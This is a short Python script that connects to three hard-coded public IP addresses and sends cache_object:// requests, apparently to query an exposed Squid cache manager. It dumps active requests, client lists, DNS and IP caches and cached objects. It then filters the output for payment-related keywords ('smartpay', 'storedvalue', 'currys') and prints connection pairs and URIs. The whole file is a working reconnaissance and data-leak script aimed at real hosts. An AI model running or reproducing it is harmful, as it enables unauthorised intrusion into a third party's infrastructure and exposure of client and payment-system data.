import socket, time, re

IPS = ['52.49.32.208','63.32.253.39','52.211.245.58']

def mgr(what, ip='52.49.32.208', timeout=6, maxread=300000):
    try:
        s=socket.create_connection((ip,80),timeout=3); s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'%what).encode())
        d=b''
        while True:
            x=s.recv(65536)
            if not x: break
            d+=x
            if len(d)>maxread: break
        s.close()
        if b'\r\n\r\n' in d: return d.split(b'\r\n\r\n',1)[1]
        return d
    except Exception as e:
        return ('ERR %s %s'%(type(e).__name__,str(e)[:80])).encode()

for ip in IPS:
    b = mgr('info', ip)
    print('IP', ip, 'info len', len(b), b[:60].replace(b'\n',b' ').decode('utf8','replace'))

for w in ['active_requests','client_list','fqdncache','ipcache','objects']:
    t0=time.time(); b=mgr(w)
    s=b.decode('utf8','replace')
    print('==',w,'len',len(b),'%.1fs'%(time.time()-t0),'lines',s.count('\n'))
    hk=[l.strip() for l in s.split('\n') if any(k in l.lower() for k in ['storedvalue','svs','dxcrg','dxrwg','wbiprod','currys','smartpay'])]
    print('  hitlines', len(hk), hk[:5])
    if w=='active_requests':
        conns = re.findall(r'Connection: (0x[0-9a-f]+)', s)
        remotes = re.findall(r'remote: (\S+)', s); locals_=re.findall(r'local: (\S+)', s)
        uris = re.findall(r'\nuri (\S+)', s); lt = re.findall(r'logType (\S+)', s)
        print('  conns', len(conns), 'pairs', list(zip(remotes, locals_))[:12])
        print('  uris', uris[:12])
        print('  logtypes', lt[:12])
        print('  HEAD', repr(s[:1800]))
    if w=='fqdncache':
        print('  HEAD', repr(s[:1200]))
    if w=='client_list':
        print('  HEAD', repr(s[:1200]))
